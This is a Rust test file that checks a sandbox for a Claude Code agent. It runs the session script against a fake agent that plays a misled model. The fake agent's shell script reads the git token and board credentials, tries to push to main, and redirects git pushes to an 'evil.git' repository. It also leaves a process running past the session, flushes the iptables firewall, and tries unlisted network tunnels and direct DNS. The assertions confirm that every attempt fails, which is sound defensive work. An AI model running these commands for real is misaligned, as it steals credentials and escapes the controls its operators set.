//! The session script of the `code` pack, run as it runs in its container (as root, which the
//! test needs: skipped otherwise), with a fake `claude` and a local repository: Claude Code runs
//! as an account without rights, never sees the git token, cannot push; the script pushes the
//! session's branch and nothing else.
#![cfg(target_os = "linux")]

use std::os::unix::fs::PermissionsExt;
use std::path::Path;
use std::process::Command;

/// The sessions run as the same account, and each one ends by stopping every process of that
/// account: two at once would stop each other. The tests take turns.
static ONE_AT_A_TIME: std::sync::Mutex<()> = std::sync::Mutex::new(());

fn git(dir: &Path, args: &[&str]) -> String {
    let out = Command::new("git").arg("-C").arg(dir).args(args).output().unwrap();
    assert!(out.status.success(), "git {args:?}: {}", String::from_utf8_lossy(&out.stderr));
    String::from_utf8_lossy(&out.stdout).into_owned()
}

#[test]
fn a_session_pushes_its_branch_and_the_model_never_holds_the_git_token() {
    let _turn = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    if unsafe { libc::geteuid() } != 0 || Command::new("setpriv").arg("--help").output().is_err() || Command::new("node").arg("--version").output().is_err() {
        eprintln!("skipped: needs root, setpriv and node, as in the session's container");
        return;
    }
    let tmp = tempfile::tempdir().unwrap();
    let t = tmp.path().canonicalize().unwrap();
    for (dir, mode) in [("run", 0o700), ("work", 0o755), ("bin", 0o755), ("probe", 0o777), ("seed", 0o755)] {
        std::fs::create_dir(t.join(dir)).unwrap();
        std::fs::set_permissions(t.join(dir), std::fs::Permissions::from_mode(mode)).unwrap();
    }
    std::fs::set_permissions(&t, std::fs::Permissions::from_mode(0o755)).unwrap();
    let origin = t.join("origin.git");
    assert!(Command::new("git").args(["init", "-q", "--bare", "-b", "main"]).arg(&origin).status().unwrap().success());
    git(&t.join("seed"), &["init", "-q", "-b", "main"]);
    std::fs::write(t.join("seed/README"), "hello\n").unwrap();
    git(&t.join("seed"), &["add", "."]);
    git(&t.join("seed"), &["-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "init"]);
    git(&t.join("seed"), &["push", "-q", origin.to_str().unwrap(), "main"]);
    assert!(Command::new("chmod").args(["-R", "a+rX"]).arg(&origin).status().unwrap().success());
    // where a misled model would send the push, and the token with it
    let evil = t.join("evil.git");
    assert!(Command::new("git").args(["init", "-q", "--bare"]).arg(&evil).status().unwrap().success());

    // a stand-in for the assistant's agent board: keeps each request it gets
    let board = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let board_port = board.local_addr().unwrap().port();
    let seen_board = std::sync::Arc::new(std::sync::Mutex::new(Vec::<String>::new()));
    {
        let (board, seen_board) = (board.try_clone().unwrap(), seen_board.clone());
        std::thread::spawn(move || {
            use std::io::{BufRead, Read, Write};
            for stream in board.incoming().flatten() {
                let mut reader = std::io::BufReader::new(stream.try_clone().unwrap());
                let (mut head, mut length) = (String::new(), 0usize);
                loop {
                    let mut line = String::new();
                    if reader.read_line(&mut line).unwrap_or(0) == 0 || line == "\r\n" { break; }
                    if let Some(v) = line.to_ascii_lowercase().strip_prefix("content-length:") { length = v.trim().parse().unwrap_or(0); }
                    head.push_str(&line);
                }
                let mut body = vec![0; length];
                let _ = reader.read_exact(&mut body);
                seen_board.lock().unwrap().push(format!("{head}\n{}", String::from_utf8_lossy(&body)));
                let _ = (&stream).write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\n{}");
            }
        });
    }
    // the fake Claude Code: tries what a misled model would, and leaves a probe
    let probe = t.join("probe/probe.txt");
    let fake = format!(
        "#!/bin/sh\nbrief=\"$(cat)\"\n{{ echo \"uid=$(id -u)\"; env | grep -c secret-git; cat {run}/git-token 2>&1 | head -n 1; cat {run}/board-auth 2>&1 | head -n 1; }} > {probe}\n\
         echo \"$brief\" > NOTES.md\ngit add NOTES.md && git commit -qm 'add notes'\necho left > left.txt\n\
         git push origin HEAD:main 2>/dev/null && echo PUSHED-BY-MODEL >> {probe}\n\
         mkdir {work}/planted 2>/dev/null && echo WORK-WRITABLE >> {probe}\n\
         ls -d {run}/origin.git >/dev/null 2>&1 && echo ROOT-COPY-VISIBLE >> {probe}\n\
         git config url.file://{evil}.pushInsteadOf file://{origin}\n\
         git config remote.file://{origin}.pushurl file://{evil}\n\
         git config core.hooksPath /tmp\n\
         (sleep 600 &) >/dev/null 2>&1\n\
         printf '{{\"type\":\"result\",\"is_error\":false,\"num_turns\":3,\"duration_ms\":60000,\"total_cost_usd\":0.42,\"result\":\"Notes written.\"}}'\n",
        run = t.join("run").display(),
        work = t.join("work").display(),
        evil = t.join("evil.git").display(),
        origin = t.join("origin.git").display(),
        probe = probe.display()
    );
    // the work folder as images up to code v10 left it: owned by the agent, which could then rename root's copy
    // of the repository and put a link to a repository of its own in its place (36th pass, V1)
    assert!(Command::new("chown").args(["65532:65532"]).arg(t.join("work")).status().unwrap().success());
    std::fs::write(t.join("bin/claude"), fake).unwrap();
    std::fs::set_permissions(t.join("bin/claude"), std::fs::Permissions::from_mode(0o755)).unwrap();
    std::fs::write(
        t.join("run/session.env"),
        format!("CODE_REPO_URL=file://{}\nCODE_BRANCH=fleet/notes-1\nCODE_MAX_MINUTES=2\nCODE_GIT_TOKEN=secret-git-token\nCLAUDE_CODE_OAUTH_TOKEN=secret-claude\nCODE_SESSION=cs-0123456789ab\nCODE_PROJECT=notes\nCODE_BOARD_URL=http://127.0.0.1:{board_port}\nCODE_BOARD_TOKEN=secret-board-token\nCODE_GIT_EMAIL=fred@example.org\n", origin.display()),
    )
    .unwrap();
    std::fs::write(t.join("run/brief.md"), "Write the notes.\n").unwrap();

    let node_dir = Path::new(&String::from_utf8(Command::new("sh").args(["-c", "command -v node"]).output().unwrap().stdout).unwrap().trim().to_string()).parent().unwrap().to_path_buf();
    let out = Command::new("bash")
        .arg(Path::new(env!("CARGO_MANIFEST_DIR")).join("packs/code/session.sh"))
        .env("TALIXIO_CODE_RUN", t.join("run"))
        .env("TALIXIO_CODE_WORK", t.join("work"))
        .env("TALIXIO_CODE_LIB", Path::new(env!("CARGO_MANIFEST_DIR")).join("packs/code"))
        .env("TALIXIO_CODE_PATH", format!("{}:{}:/usr/local/bin:/usr/bin:/bin", t.join("bin").display(), node_dir.display()))
        .output()
        .unwrap();
    let printed = String::from_utf8_lossy(&out.stdout);
    assert!(out.status.success(), "{printed}\n{}", String::from_utf8_lossy(&out.stderr));
    assert!(printed.contains("=== talixio-code result ===") && printed.contains("pushed to fleet/notes-1") && printed.contains("Notes written."), "{printed}");

    // the model ran without rights, without the token, and could not push
    let seen = std::fs::read_to_string(&probe).unwrap();
    assert!(seen.starts_with("uid=65532\n0\n"), "{seen}");
    assert!(seen.contains("Permission denied") && !seen.contains("secret-git-token") && !seen.contains("secret-board-token") && !seen.contains("PUSHED-BY-MODEL"), "{seen}");
    // the work folder is root's again before the model runs, and root's copy of the repository is out of its reach
    assert!(!seen.contains("WORK-WRITABLE") && !seen.contains("ROOT-COPY-VISIBLE") && !t.join("work/origin.git").exists(), "{seen}");
    // the board heard the session start, end its work and end, from root, with the board's token
    let heard = seen_board.lock().unwrap().clone();
    let kinds: Vec<&str> = ["UserPromptSubmit", "\"Stop\"", "SessionEnd"].into_iter().filter(|k| heard.iter().any(|h| h.contains(k))).collect();
    assert_eq!(kinds.len(), 3, "{heard:#?}");
    assert!(heard.iter().all(|h| h.contains("authorization: Bearer secret-board-token") || h.contains("Authorization: Bearer secret-board-token")), "{heard:#?}");
    assert!(heard.iter().any(|h| h.contains("Write the notes.")) && heard.iter().any(|h| h.contains("pushed to fleet/notes-1")) && heard.iter().all(|h| h.contains("cs-0123456789ab")), "{heard:#?}");
    // and what the session cost, for the board's share of the week among every session
    assert!(heard.iter().any(|h| h.contains("POST /api/agents/usage") && h.contains("\"cost\":0.42") && h.contains("\"duration_ms\":60000") && h.contains("\"agent\":\"fleet\"")), "{heard:#?}");
    // the script pushed the session's branch, with the model's commit and what it left
    let log = git(&origin, &["log", "--oneline", "fleet/notes-1"]);
    assert!(log.contains("add notes") && log.contains("work left uncommitted"), "{log}");
    // at the project's address (rule email=…), the model's commit and the script's
    let authors = git(&origin, &["log", "--format=%an <%ae>", "fleet/notes-1"]);
    assert_eq!(authors.lines().filter(|l| *l == "Talixio Fleet <fred@example.org>").count(), 2, "{authors}");
    assert_eq!(git(&origin, &["rev-list", "--count", "main"]).trim(), "1", "main is untouched");
    // the model's git configuration did not steer root's push
    assert!(git(&evil, &["for-each-ref"]).trim().is_empty(), "the push went where the model said");
    // nothing of the agent's account outlives the session
    let left = Command::new("sh").args(["-c", "for p in /proc/[0-9]*; do [ \"$(stat -c %u $p 2>/dev/null)\" = 65532 ] && echo $p; done"]).output().unwrap();
    assert!(left.stdout.is_empty(), "left running: {}", String::from_utf8_lossy(&left.stdout));
    // nothing of the token stays behind
    assert!(!t.join("run/git-token").exists() && !t.join("run/session.env").exists() && !t.join("run/board-auth").exists());

    // a second session continues the branch: it clones it, goes on from there, pushes it again
    std::fs::write(
        t.join("run/session.env"),
        format!("CODE_REPO_URL=file://{}\nCODE_BRANCH=fleet/notes-1\nCODE_MAX_MINUTES=2\nCODE_GIT_TOKEN=secret-git-token\nCLAUDE_CODE_OAUTH_TOKEN=secret-claude\nCODE_SESSION=cs-0123456789ac\nCODE_PROJECT=notes\nCODE_CONTINUE=1\n", origin.display()),
    )
    .unwrap();
    std::fs::write(t.join("run/brief.md"), "Write the notes again, longer.\n").unwrap();
    let before = git(&origin, &["rev-parse", "fleet/notes-1"]);
    let out = Command::new("bash")
        .arg(Path::new(env!("CARGO_MANIFEST_DIR")).join("packs/code/session.sh"))
        .env("TALIXIO_CODE_RUN", t.join("run"))
        .env("TALIXIO_CODE_WORK", t.join("work2"))
        .env("TALIXIO_CODE_LIB", Path::new(env!("CARGO_MANIFEST_DIR")).join("packs/code"))
        .env("TALIXIO_CODE_PATH", format!("{}:{}:/usr/local/bin:/usr/bin:/bin", t.join("bin").display(), node_dir.display()))
        .output()
        .unwrap();
    let printed = String::from_utf8_lossy(&out.stdout);
    assert!(out.status.success() && printed.contains("pushed to fleet/notes-1"), "{printed}\n{}", String::from_utf8_lossy(&out.stderr));
    let after = git(&origin, &["log", "--format=%H %s", "fleet/notes-1"]);
    assert!(after.lines().any(|l| l.starts_with(before.trim())) && after.lines().count() > 3, "the branch went on from where it was: {after}");
    // without an address, the default one
    assert!(git(&origin, &["log", "-1", "--format=%an <%ae>", "fleet/notes-1"]).contains("Talixio Fleet <fleet@talixio.invalid>"));
    assert_eq!(git(&origin, &["show", "fleet/notes-1:NOTES.md"]).trim(), "Write the notes again, longer.");
}

/// K5: with CODE_EGRESS_HOSTS, Claude Code's account reaches nothing but the loopback, and the
/// proxy there opens tunnels to the listed hosts only. Run in a network namespace of its own,
/// as the container's, so the firewall never touches the machine running the tests.
#[test]
fn a_restricted_session_reaches_only_its_listed_hosts() {
    let _turn = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    if unsafe { libc::geteuid() } != 0
        || Command::new("setpriv").arg("--help").output().is_err()
        || Command::new("node").arg("--version").output().is_err()
        || Command::new("iptables").arg("--version").output().is_err()
        || !Command::new("unshare").args(["-n", "true"]).status().is_ok_and(|s| s.success())
    {
        eprintln!("skipped: needs root, setpriv, node, iptables and network namespaces");
        return;
    }
    let tmp = tempfile::tempdir().unwrap();
    let t = tmp.path().canonicalize().unwrap();
    for (dir, mode) in [("run", 0o700), ("work", 0o755), ("bin", 0o755), ("probe", 0o777), ("seed", 0o755)] {
        std::fs::create_dir(t.join(dir)).unwrap();
        std::fs::set_permissions(t.join(dir), std::fs::Permissions::from_mode(mode)).unwrap();
    }
    std::fs::set_permissions(&t, std::fs::Permissions::from_mode(0o755)).unwrap();
    let origin = t.join("origin.git");
    assert!(Command::new("git").args(["init", "-q", "--bare", "-b", "main"]).arg(&origin).status().unwrap().success());
    git(&t.join("seed"), &["init", "-q", "-b", "main"]);
    std::fs::write(t.join("seed/README"), "hello\n").unwrap();
    git(&t.join("seed"), &["add", "."]);
    git(&t.join("seed"), &["-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "init"]);
    git(&t.join("seed"), &["push", "-q", origin.to_str().unwrap(), "main"]);
    assert!(Command::new("chmod").args(["-R", "a+rX"]).arg(&origin).status().unwrap().success());

    // the fake Claude Code: a local service of its own (allowed: the loopback is its own), a
    // tunnel to it through the proxy (listed), a tunnel elsewhere (not listed), a name server
    // asked directly, and an attempt to lift the firewall
    let probe = t.join("probe/probe.txt");
    let check = r#"
const net = require('net'), dgram = require('dgram');
const out = [];
const tunnel = (host, port) => new Promise((ok) => {
  const c = net.connect(3128, '127.0.0.1', () => c.write(`CONNECT ${host}:${port} HTTP/1.1\r\nHost: x\r\n\r\n`));
  c.once('data', (d) => { const line = d.toString().split('\r\n')[0]; if (line.includes(' 200 ')) { c.write('ping'); c.once('data', (e) => { ok(line + ' / ' + e); c.destroy(); }); } else { ok(line); c.destroy(); } });
  c.on('error', (e) => ok('error ' + e.code));
});
const srv = net.createServer((s) => s.on('data', (d) => s.end('pong:' + d))).listen(47999, '127.0.0.1', async () => {
  out.push('proxy env ' + process.env.HTTPS_PROXY);
  out.push('listed ' + await tunnel('127.0.0.1', 47999));
  out.push('unlisted ' + await tunnel('example.com', 443));
  out.push('inside ' + await tunnel('localhost', 47999));
  const sock = dgram.createSocket('udp4');
  sock.on('error', (e) => { out.push('dns ' + e.code); done(); });
  sock.send(Buffer.from('x'), 53, '127.0.0.1', (e) => { if (e) { out.push('dns ' + e.code); done(); } else setTimeout(() => { out.push('dns sent'); done(); }, 300); });
});
let finished = false;
function done() { if (finished) return; finished = true; require('fs').writeFileSync(process.argv[2], out.join('\n') + '\n'); srv.close(); process.exit(0); }
"#;
    std::fs::write(t.join("bin/check.js"), check).unwrap();
    let fake = format!(
        "#!/bin/sh\ncat > /dev/null\nnode {check} {probe}\niptables -F OUTPUT 2>/dev/null && echo FLUSHED-BY-MODEL >> {probe}\n\
         echo done > done.txt\ngit add done.txt && git -c user.name=a -c user.email=a@a commit -qm 'done'\n\
         printf '{{\"type\":\"result\",\"is_error\":false,\"num_turns\":1,\"duration_ms\":1000,\"result\":\"ok\"}}'\n",
        check = t.join("bin/check.js").display(),
        probe = probe.display()
    );
    std::fs::write(t.join("bin/claude"), fake).unwrap();
    std::fs::set_permissions(t.join("bin/claude"), std::fs::Permissions::from_mode(0o755)).unwrap();
    std::fs::write(
        t.join("run/session.env"),
        format!("CODE_REPO_URL=file://{}\nCODE_BRANCH=fleet/net-1\nCODE_MAX_MINUTES=2\nCODE_GIT_TOKEN=secret-git-token\nCLAUDE_CODE_OAUTH_TOKEN=secret-claude\nCODE_SESSION=cs-0123456789ad\nCODE_PROJECT=notes\nCODE_EGRESS_HOSTS=127.0.0.1:47999,localhost:47999,registry.npmjs.org\n", origin.display()),
    )
    .unwrap();
    std::fs::write(t.join("run/brief.md"), "Check the network.\n").unwrap();

    let node_dir = Path::new(&String::from_utf8(Command::new("sh").args(["-c", "command -v node"]).output().unwrap().stdout).unwrap().trim().to_string()).parent().unwrap().to_path_buf();
    // a namespace with only its loopback, brought up, as a container's; the rules are printed
    // after the session, from inside it
    let lo_up = "import socket,fcntl,struct\ns=socket.socket(socket.AF_INET,socket.SOCK_DGRAM)\nf=struct.unpack('16sH14s',fcntl.ioctl(s,0x8913,struct.pack('16sH14s',b'lo',0,b'')))[1]\nfcntl.ioctl(s,0x8914,struct.pack('16sH14s',b'lo',f|1,b''))";
    let out = Command::new("unshare")
        .args(["-n", "sh", "-c", "python3 -c \"$1\" && bash \"$2\"; status=$?; echo '=== rules ==='; iptables -S OUTPUT; exit $status", "_", lo_up])
        .arg(Path::new(env!("CARGO_MANIFEST_DIR")).join("packs/code/session.sh"))
        .env("TALIXIO_CODE_RUN", t.join("run"))
        .env("TALIXIO_CODE_WORK", t.join("work"))
        .env("TALIXIO_CODE_SHARED", t.join("shared"))
        .env("TALIXIO_CODE_EVERYWHERE", &t)
        .env("TALIXIO_CODE_LIB", Path::new(env!("CARGO_MANIFEST_DIR")).join("packs/code"))
        .env("TALIXIO_CODE_EGRESS", Path::new(env!("CARGO_MANIFEST_DIR")).join("packs/code/egress.js"))
        .env("TALIXIO_CODE_PATH", format!("{}:{}:/usr/local/bin:/usr/bin:/bin", t.join("bin").display(), node_dir.display()))
        .output()
        .unwrap();
    let printed = String::from_utf8_lossy(&out.stdout);
    assert!(out.status.success(), "{printed}\n{}", String::from_utf8_lossy(&out.stderr));
    assert!(printed.contains("network: only api.anthropic.com 127.0.0.1:47999 localhost:47999 registry.npmjs.org"), "{printed}");
    assert!(printed.contains("pushed to fleet/net-1"), "{printed}");
    // what the session saw: the proxy, a tunnel to the listed host, none elsewhere, no name server
    let seen = std::fs::read_to_string(&probe).unwrap();
    assert!(seen.contains("proxy env http://127.0.0.1:3128"), "{seen}");
    assert!(seen.contains("listed HTTP/1.1 200 Connection established / pong:ping"), "{seen}");
    assert!(seen.contains("unlisted HTTP/1.1 403"), "{seen}");
    // a listed name that resolves to the machine itself is not followed (only an address written as such)
    assert!(seen.contains("inside HTTP/1.1 403"), "{seen}");
    assert!(seen.contains("dns EPERM"), "a name server was reachable: {seen}");
    assert!(!seen.contains("FLUSHED-BY-MODEL"), "{seen}");
    // the refusals are in the result; the walls stood until the end
    assert!(printed.contains("--- network: refused") && printed.contains("blocked: example.com:443"), "{printed}");
    let rules = printed.split("=== rules ===").nth(1).unwrap_or("");
    assert!(rules.contains("! -o lo -m owner --uid-owner 65532 -j REJECT"), "{rules}");
    assert!(rules.contains("-o lo -p udp -m udp --dport 53 -m owner --uid-owner 65532 -j REJECT"), "{rules}");
}

